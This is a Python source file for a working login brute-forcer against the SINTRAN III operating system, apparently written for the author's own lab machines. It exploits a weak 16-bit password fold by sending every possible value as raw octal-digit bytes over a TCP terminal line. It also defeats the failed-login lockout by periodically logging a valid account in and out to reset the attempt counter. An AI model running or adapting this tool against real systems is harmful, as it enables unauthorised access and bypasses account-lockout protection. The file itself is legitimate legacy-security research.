#!/usr/bin/env python3
# SINTRAN III login brute-forcer using the "octal fixed point" of the 16-bit
# password fold (see PASSWORD-ALGORITHM.md, section 3).
#
# The stored password is one 16-bit word produced by the fold
#     acc = ROL16(acc, 3) + char      (per typed character)
# Because ROL16(acc, 3) == acc * 8 whenever the top 3 bits of acc are zero, the
# fold is Horner's method in base 8. So feeding a value V back in as its OWN
# octal digits - entered as RAW BYTES 0x00..0x07, not the ASCII characters
# '0'..'7' - reconstructs V exactly, for every 16-bit V. That means a login
# only compares the 16-bit word, so trying every word 0..65535 (as its octal
# digits) is guaranteed to hit the stored word.
#
# This tool does exactly that over the plain-TCP SINTRAN terminal line: for each
# candidate word V it drives the ENTER / PASSWORD: dialog, sends V's octal digits
# as raw bytes, and watches for the "OK" that only a correct login prints.
#
# CAVEAT (from PASSWORD-ALGORITHM.md): octal digit 0 is NUL and digit 7 is BEL.
# Some drivers swallow NUL or treat BEL specially, so a candidate whose octal
# form contains a 0 or a 7 may not transmit cleanly and can be skipped by the
# driver. It never causes a false positive; it can only cause the true word to
# be unreachable IF that word's octal form contains a 0 or 7. Words whose octal
# digits are all in 1..6 are always reachable.
#
# This is an operational reverse-engineering tool for Ronny's own lab machines,
# the terminal-side companion to sintran-passcrack.c / sintran-passdb.c (which
# invert the fold offline once the stored word is known).

import argparse
import socket
import sys
import time

MAX_WORD = 0o177777          # 65535, the largest 16-bit value
WORD_COUNT = MAX_WORD + 1    # 65536 candidate words


def octal_digit_bytes(value):
    """Return V's octal digits as raw bytes 0x00..0x07 (the backdoor keystrokes).

    oct(0) -> '0' -> b'\\x00'; oct(590) -> '1116' -> b'\\x01\\x01\\x01\\x06'.
    """
    digits = oct(value)[2:]              # strip the '0o' prefix
    return bytes(int(d) for d in digits)


def is_reachable(value):
    """True if V's octal digits are all 1..6 - i.e. no digit 0 (NUL) and no
    digit 7 (BEL). Only these words can be entered reliably from a terminal; a
    0 or 7 octal digit sends a control byte the driver swallows or treats
    specially, which both fails that word and corrupts the login line.
    """
    for d in oct(value)[2:]:
        if d in "07":
            return False
    return True


def count_reachable(lo, hi):
    """How many words in [lo, hi] are reachable (octal digits all 1..6)."""
    n = 0
    for v in range(lo, hi + 1):
        if is_reachable(v):
            n += 1
    return n


class SintranLine:
    """One plain-TCP SINTRAN terminal line, driven prompt by prompt."""

    def __init__(self, host, port, timeout):
        self.timeout = timeout
        self.sock = socket.create_connection((host, port), timeout=timeout)
        self.sock.setblocking(False)
        self.buf = ""      # everything received so far, decoded latin-1
        self.scan = 0      # search prompts only in text past this point

    def send(self, data):
        if isinstance(data, str):
            data = data.encode("latin-1")
        self.sock.sendall(data)

    def sendraw(self, raw_bytes):
        self.sock.sendall(raw_bytes)

    def expect(self, tokens, timeout=None):
        """Read until one of tokens appears in the unscanned tail.

        Returns the matched token, or None on timeout. On a match, self.scan is
        advanced past it so recurring prompts (ENTER, PASSWORD:) do not re-match
        a previous cycle's text.
        """
        if isinstance(tokens, str):
            tokens = [tokens]
        deadline = time.monotonic() + (timeout if timeout is not None else self.timeout)
        while True:
            # Already in the buffer?
            best_pos = None
            best_tok = None
            for tok in tokens:
                p = self.buf.find(tok, self.scan)
                if p != -1 and (best_pos is None or p < best_pos):
                    best_pos = p
                    best_tok = tok
            if best_tok is not None:
                self.scan = best_pos + len(best_tok)
                return best_tok
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                return None
            self.sock.settimeout(remaining)
            try:
                chunk = self.sock.recv(4096)
            except socket.timeout:
                return None
            except BlockingIOError:
                time.sleep(0.01)
                continue
            if not chunk:
                return None  # line closed
            self.buf += chunk.decode("latin-1", "replace")

    def resync(self, tries=8):
        """Force the line back to a fresh ENTER prompt and clear the buffer.

        Used to recover after a desync - a NUL/BEL octal digit can disturb the
        login dialog, and the escalating failed-login throttle can stretch a
        prompt out. ESC returns a SINTRAN line to the login prompt.
        """
        self.buf = ""
        self.scan = 0
        for i in range(tries):
            self.sendraw(b"\x1b")
            if self.expect("ENTER", timeout=5.0) is not None:
                return True
        return False

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass


def wake(line, tries=8):
    """Get the line to an ENTER login prompt.

    A freshly connected SINTRAN line may not be ready the instant the TCP socket
    opens, so a single ESC can be lost. Nudge it a few times - ESC, then CR -
    waiting a few seconds each time for the ENTER prompt to appear.
    """
    for i in range(tries):
        line.sendraw(b"\x1b" if i % 2 == 0 else b"\r")
        if line.expect("ENTER", timeout=4.0) is not None:
            return
    raise RuntimeError("no ENTER prompt after repeated ESC/CR - is SINTRAN up "
                       "and AVAILABLE, and is a terminal line free?")


def try_word(line, user, value, per_attempt_timeout):
    """One login attempt with word `value`.

    Returns one of:
      "ok"     - success ('OK' seen)
      "miss"   - clean wrong password (back at ENTER)
      "locked" - '*** TOO MANY ATTEMPTS TO ENTER ***' (terminal disabled)
      "desync" - the dialog did not reach PASSWORD:, or gave none of the above
    We arrive here sitting at an ENTER prompt (initial wake, the miss path of the
    previous attempt, or the caller just reset/resynced the dialog).
    """
    line.send(user + "\r")
    tok = line.expect(["PASSWORD:", "TOO MANY", "ENTER"], timeout=per_attempt_timeout)
    if tok == "TOO MANY":
        return "locked"
    if tok != "PASSWORD:":
        return "desync"  # username did not take
    line.sendraw(octal_digit_bytes(value) + b"\r")
    tok = line.expect(["OK", "TOO MANY", "ENTER"], timeout=per_attempt_timeout)
    if tok == "OK":
        return "ok"
    if tok == "TOO MANY":
        return "locked"
    if tok == "ENTER":
        return "miss"
    return "desync"


def reset_login(line, reset_user, reset_pass, per_attempt_timeout):
    """Perform a real successful login + logout to re-zero the per-terminal
    failed-attempt counter (the carved ,B -44, zeroed at LOGIN entry 060670).

    Returns True if the reset account logged in and out cleanly. We must be at an
    ENTER prompt on entry and we leave the line at a fresh ENTER prompt.
    """
    line.send(reset_user + "\r")
    if line.expect("PASSWORD:", timeout=per_attempt_timeout) is None:
        return False
    line.sendraw(reset_pass.encode("latin-1") + b"\r")
    # Must actually succeed - only a success exits LOGIN and lets the following
    # logout re-enter it from the top.
    if line.expect(["OK"], timeout=per_attempt_timeout) is None:
        return False
    line.send("LOGOUT\r")
    line.expect("EXIT", timeout=per_attempt_timeout)
    return line.resync()


def fmt_duration(seconds):
    seconds = float(seconds)
    if seconds < 90:
        return f"{seconds:.1f} s"
    minutes = seconds / 60.0
    if minutes < 90:
        return f"{minutes:.1f} min"
    hours = minutes / 60.0
    if hours < 48:
        return f"{hours:.2f} h"
    return f"{hours / 24.0:.2f} days"


def print_estimate(avg, start, known):
    print()
    print("=== timing estimate ===")
    print(f"measured average per attempt : {avg * 1000:.1f} ms")
    print(f"attempts per second          : {1.0 / avg:.1f}")
    if known is not None:
        n_known = known - start + 1
        print(f"known word                   : {known} (octal {oct(known)[2:]})")
        print(f"attempts to reach it (0..{known}) : {n_known}")
        print(f"estimated time to find it    : {fmt_duration(avg * n_known)}")
    n_max = WORD_COUNT - start
    print(f"worst case (all {WORD_COUNT} words)  : {fmt_duration(avg * n_max)}")
    print("========================")


def main():
    ap = argparse.ArgumentParser(description="SINTRAN octal-fold login brute-forcer")
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=9010)
    ap.add_argument("--user", required=True, help="user name to attack, e.g. BACKTEST")
    ap.add_argument("--start", type=int, default=0, help="first word to try (default 0)")
    ap.add_argument("--mode", choices=["estimate", "run"], default="estimate",
                    help="estimate: run --samples attempts and report timing; "
                         "run: keep going until found (or --max-attempts)")
    ap.add_argument("--samples", type=int, default=20,
                    help="estimate mode: how many attempts to time (default 20)")
    ap.add_argument("--max-attempts", type=int, default=0,
                    help="run mode: stop after this many (0 = until found)")
    ap.add_argument("--known", type=int, default=None,
                    help="known stored word, for the estimate (decimal)")
    ap.add_argument("--attempt-timeout", type=float, default=15.0,
                    help="seconds to wait for each prompt (default 15)")
    ap.add_argument("--progress", type=int, default=100,
                    help="run mode: print a progress line every N attempts")
    ap.add_argument("--reset-user", default=None,
                    help="run mode: a VALID account to log in + out every "
                         "--reset-every failures, re-zeroing the per-terminal "
                         "failed-login count (the carved ,B -44). E.g. SYSTEM.")
    ap.add_argument("--reset-pass", default="",
                    help="password for --reset-user (default empty, e.g. SYSTEM)")
    ap.add_argument("--reset-every", type=int, default=0,
                    help="do the reset login after this many consecutive failures "
                         "(0 = never; set to max-enter-count minus 1)")
    ap.add_argument("--clean-only", action="store_true",
                    help="skip words whose octal form has a 0 or 7 digit (NUL/BEL) "
                         "- they are not enterable from a terminal and corrupt the "
                         "line; the reachable space is the octal-1..6 words")
    args = ap.parse_args()

    line = SintranLine(args.host, args.port, args.attempt_timeout)
    try:
        wake(line)
        print(f"connected to {args.host}:{args.port}, attacking user {args.user!r}")
        if args.reset_user and args.reset_every:
            print(f"will reset via {args.reset_user!r} every {args.reset_every} "
                  f"failed attempts")

        if args.mode == "estimate":
            times = []
            value = args.start
            for i in range(args.samples):
                t0 = time.monotonic()
                status = try_word(line, args.user, value, args.attempt_timeout)
                dt = time.monotonic() - t0
                times.append(dt)
                flag = {"ok": "  <-- OK (FOUND)", "locked": "  <-- LOCKED"}.get(status, "")
                print(f"  attempt {i + 1:>3}: word {value:>6} "
                      f"(octal {oct(value)[2:]:>6})  {dt * 1000:7.1f} ms{flag}")
                if status in ("ok", "locked"):
                    print(f"\n{status.upper()} at word {value} during the sample run.")
                    break
                value += 1
            avg = sum(times) / len(times)
            print_estimate(avg, args.start, args.known)
        else:
            t_start = time.monotonic()
            value = args.start
            tried = 0
            desyncs = 0
            skipped = 0
            resets = 0
            fails_since_reset = 0
            unreachable = 0
            while value <= MAX_WORD:
                if args.max_attempts and tried >= args.max_attempts:
                    print(f"\nstopped after {tried} attempts (--max-attempts); "
                          f"next word would be {value}.")
                    break
                # Skip words that cannot be entered from a terminal (a 0 or 7
                # octal digit = NUL/BEL). They are unreachable via this backdoor
                # and sending them corrupts the line.
                if args.clean_only and not is_reachable(value):
                    unreachable += 1
                    value += 1
                    continue
                # Proactive reset: before the failed count can reach the max, log
                # a valid account in and out to re-zero the per-terminal counter.
                if (args.reset_user and args.reset_every
                        and fails_since_reset >= args.reset_every):
                    if reset_login(line, args.reset_user, args.reset_pass,
                                   args.attempt_timeout):
                        resets += 1
                        fails_since_reset = 0
                        print(f"  RESET via {args.reset_user} (login+logout) after "
                              f"{args.reset_every} failures -> counter zeroed")
                    else:
                        print(f"  reset via {args.reset_user} FAILED - continuing")
                # One word, with recovery: a NUL/BEL octal digit can desync the
                # dialog; resync (which also re-enters LOGIN) and retry.
                status = "desync"
                for attempt_no in range(5):
                    status = try_word(line, args.user, value, args.attempt_timeout)
                    if status != "desync":
                        break
                    desyncs += 1
                    if not line.resync():
                        raise RuntimeError("could not resync the line to ENTER - "
                                           "SINTRAN may be down or all lines busy")
                    fails_since_reset = 0  # resync re-entered LOGIN, counter zeroed
                tried += 1
                if status == "ok":
                    elapsed = time.monotonic() - t_start
                    print(f"\nFOUND: user {args.user} logs in with stored word "
                          f"{value} (octal {oct(value)[2:]}).")
                    print(f"  {tried} attempts in {fmt_duration(elapsed)} "
                          f"({elapsed / tried * 1000:.1f} ms/attempt); "
                          f"{resets} resets, {desyncs} desyncs, {skipped} skipped, "
                          f"{unreachable} unreachable (0/7 digit) skipped.")
                    per = elapsed / tried
                    reach_total = count_reachable(0, MAX_WORD)
                    print(f"  reachable word space (octal digits 1..6 only): "
                          f"{reach_total} of {WORD_COUNT}; at this rate the whole "
                          f"reachable space = {fmt_duration(per * reach_total)}.")
                    print(f"  backdoor keystrokes at PASSWORD: raw bytes "
                          f"{' '.join('%02X' % b for b in octal_digit_bytes(value))} then CR.")
                    break
                if status == "locked":
                    elapsed = time.monotonic() - t_start
                    print(f"\nLOCKED OUT at word {value} after {tried} attempts "
                          f"({fails_since_reset} since the last reset): "
                          f"'*** TOO MANY ATTEMPTS TO ENTER ***'. The terminal is "
                          f"disabled and needs CLEAR-ENTER-COUNT.")
                    print(f"  {resets} resets, {desyncs} desyncs, {skipped} skipped, "
                          f"{fmt_duration(elapsed)} elapsed.")
                    break
                if status == "desync":  # exhausted the retries for this word
                    skipped += 1
                    print(f"  SKIP word {value} (octal {oct(value)[2:]}) after "
                          f"5 desyncs - a NUL/BEL digit the line will not pass")
                    line.resync()
                    fails_since_reset = 0
                    value += 1
                    continue
                # status == "miss": a clean wrong password
                fails_since_reset += 1
                if args.progress and tried % args.progress == 0:
                    elapsed = time.monotonic() - t_start
                    rate = tried / elapsed
                    print(f"  ...{tried} tried, at word {value}, "
                          f"{rate:.1f}/s, {fmt_duration(elapsed)} elapsed, "
                          f"{resets} resets, {desyncs} desyncs, {skipped} skipped")
                value += 1
            else:
                print("\nexhausted all 65536 words without a hit "
                      "(a 0 or 7 octal digit in the stored word can cause this).")
    finally:
        line.close()


if __name__ == "__main__":
    main()
